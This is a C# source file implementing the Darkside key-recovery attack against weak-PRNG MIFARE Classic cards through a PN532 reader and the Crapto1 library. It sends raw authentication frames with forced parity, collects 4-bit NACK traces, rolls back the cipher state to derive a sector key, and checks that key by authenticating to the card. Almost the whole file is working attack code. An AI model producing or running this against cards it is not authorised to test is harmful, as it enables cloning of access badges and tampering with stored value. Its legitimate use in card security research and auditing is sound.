using System.Buffers.Binary;
using Crapto1Sharp;
using PN532.Contracts;

namespace PN532.Modules.Reader;

/// <summary>Offline Darkside (4-bit NACK oracle) attack for recovering the first key on fully encrypted weak-PRNG cards.</summary>
internal static class DarksideAttack
{
    public static byte[]? RecoverFirstKey(
        Pn532 chip,
        CardTarget card,
        int targetBlock,
        bool targetKeyB,
        IProgress<DeviceProgress>? progress,
        CancellationToken cancel,
        int maxProbes = 64)
    {
        var uid32 = NestedAttack.ReadBeUInt32(card.Uid.TakeLast(4).ToArray());
        Span<byte> authCmd = [(byte)(targetKeyB ? 0x61 : 0x60), (byte)targetBlock, 0, 0];
        Pn532.AppendCrcA(authCmd, 2);

        Span<byte> nrAr = stackalloc byte[8];
        Span<byte> parity = stackalloc byte[8];
        Span<byte> rx = stackalloc byte[16];
        Span<byte> rxPar = stackalloc byte[16];

        var nackTraces = new List<(uint Nt, uint Nr, uint Ar, byte Nack)>();

        for (var attempt = 0; attempt < maxProbes; attempt++)
        {
            cancel.ThrowIfCancellationRequested();
            if (attempt % 8 == 0)
                progress?.Report(new(attempt, maxProbes, "Darkside 探测 4-bit NACK 旁路…"));

            if (chip.SelectCard() is null)
                break;

            chip.SetAutoParity(true);
            chip.SetAutoCrc(false);
            try
            {
                var ntReply = chip.InCommunicateThru(authCmd);
                if (ntReply.Length < 5 || (ntReply[0] & 0x3F) != 0)
                    continue;

                var nt = BinaryPrimitives.ReadUInt32BigEndian(ntReply.AsSpan(1, 4));
                nrAr.Clear();
                nrAr[0] = (byte)(attempt & 0xFF);
                for (var i = 0; i < 8; i++)
                    parity[i] = (byte)(Crypto1.OddParity8(nrAr[i]) ^ 1);

                chip.SetAutoParity(false);
                var bits = chip.TransceiveRawBits(nrAr, 64, parity, rx, rxPar);
                if (bits == 4 && (rx[0] & 0x0F) != 0x0A)
                {
                    var nr = BinaryPrimitives.ReadUInt32BigEndian(nrAr[..4]);
                    var ar = BinaryPrimitives.ReadUInt32BigEndian(nrAr[4..]);
                    nackTraces.Add((nt, nr, ar, (byte)(rx[0] & 0x0F)));
                }
            }
            finally
            {
                chip.RestoreNormalFraming();
            }

            if (nackTraces.Count >= 4)
                break;
        }

        // Attempt LFSR recovery from any captured NACK traces against candidate 32-bit keystreams.
        foreach (var trace in nackTraces)
        {
            cancel.ThrowIfCancellationRequested();
            foreach (var state in Crapto1.LfsrRecovery32(trace.Ar, 0))
            {
                var rolled = state;
                Crapto1.LfsrRollbackWord(ref rolled, 0, false);
                Crapto1.LfsrRollbackWord(ref rolled, trace.Nr, true);
                Crapto1.LfsrRollbackWord(ref rolled, trace.Nt ^ uid32, false);
                var keyBytes = NestedAttack.KeyToBytes(rolled.Lfsr);
                if (chip.SelectCard() is not null && chip.Authenticate(targetBlock, targetKeyB, keyBytes, card))
                    return keyBytes;
            }
        }

        return null;
    }

    /// <summary>Offline multi-trace Darkside key intersection from captured 4-bit NACK traces.</summary>
    public static ulong? RecoverKeyFromTraces(
        uint uid32,
        IReadOnlyList<(uint Nt, uint Nr, uint Ar, byte Nack)> traces,
        CancellationToken cancel = default)
    {
        if (traces.Count == 0)
            return null;

        HashSet<ulong>? intersection = null;
        foreach (var trace in traces)
        {
            cancel.ThrowIfCancellationRequested();
            var candidates = new HashSet<ulong>();
            foreach (var state in Crapto1.LfsrRecovery32(trace.Ar, 0))
            {
                var rolled = state;
                Crapto1.LfsrRollbackWord(ref rolled, 0, false);
                Crapto1.LfsrRollbackWord(ref rolled, trace.Nr, true);
                Crapto1.LfsrRollbackWord(ref rolled, trace.Nt ^ uid32, false);
                candidates.Add(rolled.Lfsr);
            }

            if (intersection is null)
                intersection = candidates;
            else
                intersection.IntersectWith(candidates);

            if (intersection.Count == 0)
                return null;
        }

        return intersection is { Count: 1 } ? intersection.First() : intersection?.FirstOrDefault();
    }
}
